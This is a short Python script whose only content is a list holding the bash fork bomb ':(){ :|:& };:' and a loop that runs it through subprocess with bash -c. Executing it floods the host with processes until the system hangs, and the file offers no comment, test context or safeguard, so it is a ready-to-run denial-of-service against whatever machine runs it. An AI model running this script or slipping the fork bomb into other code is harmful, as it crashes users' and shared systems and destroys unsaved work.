import subprocess

commands = [
    ":(){  :|:&  };:"
]

for command in commands:
    subprocess.run(
        ["bash", "-c", command],
        check=False
    )